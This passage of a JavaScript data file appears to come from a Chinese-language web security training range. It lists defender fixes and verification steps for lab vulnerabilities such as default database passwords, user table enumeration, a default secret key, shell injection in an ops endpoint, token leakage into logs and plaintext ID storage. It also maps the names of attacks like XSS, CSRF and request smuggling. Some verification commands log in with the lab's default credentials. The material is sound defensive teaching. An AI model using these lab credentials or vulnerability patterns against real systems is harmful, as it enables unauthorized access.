    {
      "label": "防守方：只用服务端时间",
      "does": "使用 VS Code 打开仓库中的 deploy/range/backend/app/routers/signups.py，定位 audit 函数，改为入库时间取服务端当前时间，客户端 ts 只作参考字段，保存文件",
      "why": "审计时间必须由服务端确定，客户端时间戳不可信",
      "cmd": "    db.execute(text(\n        \"insert into range_audit (event, client_ts, created_at) \"\n        \"values (:e, :t, current_timestamp)\"), {\"e\": payload.event, \"t\": payload.ts})",
      "hot": [
        "服务端当前时间",
        "客户端时间戳不可信"
      ],
      "hotcode": [
        "current_timestamp",
        "client_ts"
      ]
    },
    {
      "label": "防守方：重启后端",
      "does": "在宿主机命令行执行以下命令，重启后端",
      "why": "后端代码改动需重启后生效"
    },
    {
      "label": "验证：时间恢复",
      "does": "重复第 2 步，再次查询入库时间",
      "why": "created_at 已恢复为当前时间，伪造的 ts 不再影响入库",
      "hot": [
        "当前时间",
        "不再影响入库"
      ]
    }
  ],
  "bulk-account": [
    {
      "label": "防守方：要求设备已注册",
      "does": "使用 VS Code 打开仓库中的 deploy/range/backend/app/routers/signups.py，定位 create_signup 函数，把「没见过的设备号直接建号」那一段删掉，换成下面三行，保存文件",
      "why": "建号属于注册动作，写报名不应顺带完成建号；设备不存在直接 403，批量建号就失效",
      "cmd": "    exists = db.execute(text(\"select 1 from range_users where device_id = :d\"),\n                        {\"d\": device}).first()\n    if not exists:\n        raise HTTPException(status_code=403, detail=\"设备未注册\")",
      "hot": [
        "403",
        "注册动作",
        "设备不存在"
      ],
      "hotcode": [
        "range_users where device_id",
        "status_code=403"
      ]
    },
    {
      "label": "防守方：重启后端",
      "does": "在宿主机命令行执行以下命令，重启后端",
      "why": "后端代码改动需重启后生效"
    },
    {
      "label": "验证：账号数不再增长",
      "does": "重复第 5 步，再查询账号数量",
      "why": "批量请求全部返回 403，range_users 表不再新增账号",
      "hot": [
        "403",
        "不再新增"
      ]
    }
  ],
  "docs-leak": [
    {
      "label": "防守方：网关恢复 404",
      "does": "在网关配置 deploy/range/nginx/default.conf 中把 /docs 与 /openapi.json 两条 location 改成 return 404，随后重载网关配置",
      "why": "入口直接关闭，不依赖后端",
      "cmd": "location = /docs { return 404; }\nlocation = /openapi.json { return 404; }\ndocker exec range-gateway nginx -s reload",
      "hot": [
        "404"
      ],
      "hotcode": [
        "return 404"
      ]
    },
    {
      "label": "防守方：后端关闭文档",
      "does": "使用 VS Code 打开仓库中的 deploy/range/backend/app/main.py，在 FastAPI 构造参数中关闭文档，保存并重启后端",
      "why": "纵深防御：入口漏了后端也不提供文档",
      "cmd": "app = FastAPI(title=settings.app_name, version=\"0.1.0\",\n                  docs_url=None, redoc_url=None, openapi_url=None)",
      "hot": [
        "纵深防御"
      ],
      "hotcode": [
        "docs_url=None"
      ]
    },
    {
      "label": "验证：两个地址均返回 404",
      "does": "重复第 1 步与第 2 步",
      "why": "两个地址均返回 404",
      "hot": [
        "404"
      ]
    }
  ],
  "default-pass": [
    {
      "label": "防守方：修改为强口令",
      "does": "在宿主机命令行，用 root 改口令",
      "why": "默认口令等于没有口令",
      "cmd": "docker exec -it range-db mysql -uroot -p -e \"alter user 'range'@'%' identified by 'R7#kq2Lm!9x';\"",
      "hot": [
        "强口令",
        "等同于无口令"
      ]
    },
    {
      "label": "验证：旧口令无法登录",
      "does": "重复第 2 步，换回旧口令",
      "why": "access denied",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 -e \"select 1;\"",
      "hot": [
        "access denied"
      ]
    }
  ],
  "enum-users": [
    {
      "label": "防守方：收窄账号权限",
      "does": "在宿主机命令行，把授权收到具体表",
      "why": "能连上不等于能看全部",
      "cmd": "docker exec -it range-db mysql -uroot -p -e \"revoke select on symbiont.* from 'range'@'%'; grant select on symbiont.saves to 'range'@'%';\"",
      "hot": [
        "grant select",
        "具体表"
      ]
    },
    {
      "label": "验证：读取被拒绝",
      "does": "重复第 3 步",
      "why": "users 表读不到，报权限不足",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 symbiont -e \"select username from users;\"",
      "hot": [
        "权限不足"
      ]
    }
  ],
  "plain-save": [
    {
      "label": "防守方：身份证号改为列级加密",
      "does": "在宿主机命令行执行以下命令：先把列加宽（密文比明文长），再用库自带的 AES_ENCRYPT 把已有数据加密，密钥放在应用的环境变量里、不进数据库",
      "why": "库里只剩密文，拖库拿到的是一串十六进制；没有应用侧那把密钥就还原不出号码，密钥与数据分开存放才有意义",
      "cmd": "docker exec -e MYSQL_PWD=<ROOT_PASSWORD> range-db mysql -uroot symbiont -e \"\n  ALTER TABLE range_users MODIFY id_card VARCHAR(255);\n  SET @k='<APP_KEY>';\n  UPDATE range_users SET id_card=HEX(AES_ENCRYPT(id_card,@k));\"",
      "hot": [
        "密文",
        "密钥",
        "不进数据库"
      ],
      "hotcode": [
        "AES_ENCRYPT",
        "VARCHAR(255)"
      ]
    },
    {
      "label": "验证：读到的是一串密文",
      "does": "重复第 3 步",
      "why": "查出来的身份证号是十六进制密文（形如 53FFD201…），没有密钥无法还原",
      "hot": [
        "十六进制密文",
        "无法还原"
      ]
    }
  ],
  "secret-default": [
    {
      "label": "防守方：增加启动校验",
      "does": "使用 VS Code 打开仓库中的 deploy/range/backend/app/config.py，加一个校验：取值等于默认值就抛错，保存文件",
      "why": "缺失的密钥要在启动阶段暴露，不能带着公开密钥上线",
      "cmd": "    @field_validator(\"secret_key\")\n    @classmethod\n    def _no_default(cls, v: str) -> str:\n        if v == \"dev-secret-change-me\":\n            raise ValueError(\"secret_key 必须用环境变量注入\")\n        return v",
      "hot": [
        "启动阶段暴露",
        "公开密钥"
      ],
      "hotcode": [
        "field_validator",
        "raise ValueError"
      ]
    },
    {
      "label": "验证：容器反复重启",
      "does": "在宿主机命令行执行以下命令，查看容器状态",
      "why": "容器处于 restarting，日志里写着 secret_key 必须用环境变量注入，服务起不来",
      "cmd": "docker ps -a --filter name=range-backend --format \"{{.Status}}\"\ndocker logs range-backend --tail 5",
      "hot": [
        "restarting",
        "起不来"
      ]
    },
    {
      "label": "重置：恢复代码与后端",
      "does": "在知识点页点「重置靶场环境」，或执行 scripts\\range_reset.ps1",
      "why": "该关演示的是「缺配置就启动失败」，不是让后端长期挂着",
      "hot": [
        "重置"
      ]
    }
  ],
  "container-user": [
    {
      "label": "防守方：参数不再拼 shell、不挂 socket、非 root",
      "does": "把运维接口的参数改成白名单校验或列表形式，去掉 docker socket 挂载，容器改回非 root 运行",
      "why": "链条从注入开始，注入没了后面的逃逸都用不上；socket 与非 root 是纵深防御",
      "cmd": "# 接口改成不接受任意参数：\n@router.get(\"/ops/ls\")\ndef ops_ls(path: str = \".\") -> dict[str, Any]:\n    if path not in ALLOWED_DIRS:\n        raise HTTPException(status_code=400, detail=\"路径不在白名单\")\n    return {\"out\": os.listdir(path)}",
      "hot": [
        "白名单",
        "去掉 docker socket",
        "非 root"
      ],
      "hotcode": [
        "ALLOWED_DIRS",
        "status_code=400"
      ]
    }
  ],
  "log-mask": [
    {
      "label": "防守方：修改日志格式并重载",
      "does": "在网关配置 deploy/range/nginx/default.conf 中把 log_format 的 $request 改成 $request_method $uri，随后重载网关",
      "why": "只记方法和路径，查询串不再落盘，敏感字段进不了日志",
      "cmd": "log_format range '$remote_addr \"$request_method $uri\" $status ...';\ndocker exec range-gateway nginx -s reload",
      "hot": [
        "$request_method $uri",
        "不再落盘"
      ],
      "hotcode": [
        "$request_method $uri"
      ]
    },
    {
      "label": "验证：日志里只剩路径",
      "does": "重复第 2 步，再看网关日志",
      "why": "同一请求在日志中只有「GET /api/v1/signups」，token 不再出现",
      "hot": [
        "只剩路径",
        "token 不再出现"
      ]
    }
  ],
  "tag-float": [
    {
      "label": "防守方：部署改用 sha 或 digest",
      "does": "compose 里的 image 用具体 sha，不用 latest / local",
      "why": "名字钉死，回滚和复现才说得清",
      "hot": [
        "sha",
        "digest",
        "固定"
      ]
    }
  ],
  "env-plain": [
    {
      "label": "防守方：收紧密钥管理",
      "does": "口令交给 secret manager，或至少收紧文件权限并定期轮换",
      "why": "文件权限和密钥托管才是本机这一层的保护",
      "hot": [
        "密钥管理",
        "收紧文件权限",
        "轮换"
      ]
    }
  ]
};
window.RANGE_NAMES = {
  "clickjack": "点击劫持",
  "csrf": "跨站请求伪造",
  "cors-read": "跨站读取",
  "tamper": "报名状态篡改",
  "xss": "存储型 XSS",
  "direct-origin": "直连源站",
  "direct-db": "直连数据库",
  "rate-bypass": "限流绕过",
  "xff": "伪造 X-Forwarded-For",
  "burst": "并发打爆",
  "body": "超大请求体",
  "slow": "慢连接",
  "smuggling": "请求走私",
  "noauth-write": "无认证写报名",
  "guess-id": "猜测设备 id 读取报名",
  "base-rev": "base_rev 竞态覆盖",
  "ts-forge": "事件时间戳伪造",
  "bulk-account": "批量建号",
  "docs-leak": "接口文档泄漏",
  "default-pass": "默认口令",
  "enum-users": "枚举 users 表",
  "plain-save": "存档明文",
  "secret-default": "secret_key 默认值",
  "container-user": "容器权限",
  "log-mask": "日志脱敏",
  "tag-float": "镜像 tag 浮动",
  "env-plain": ".env 明文密钥"
};
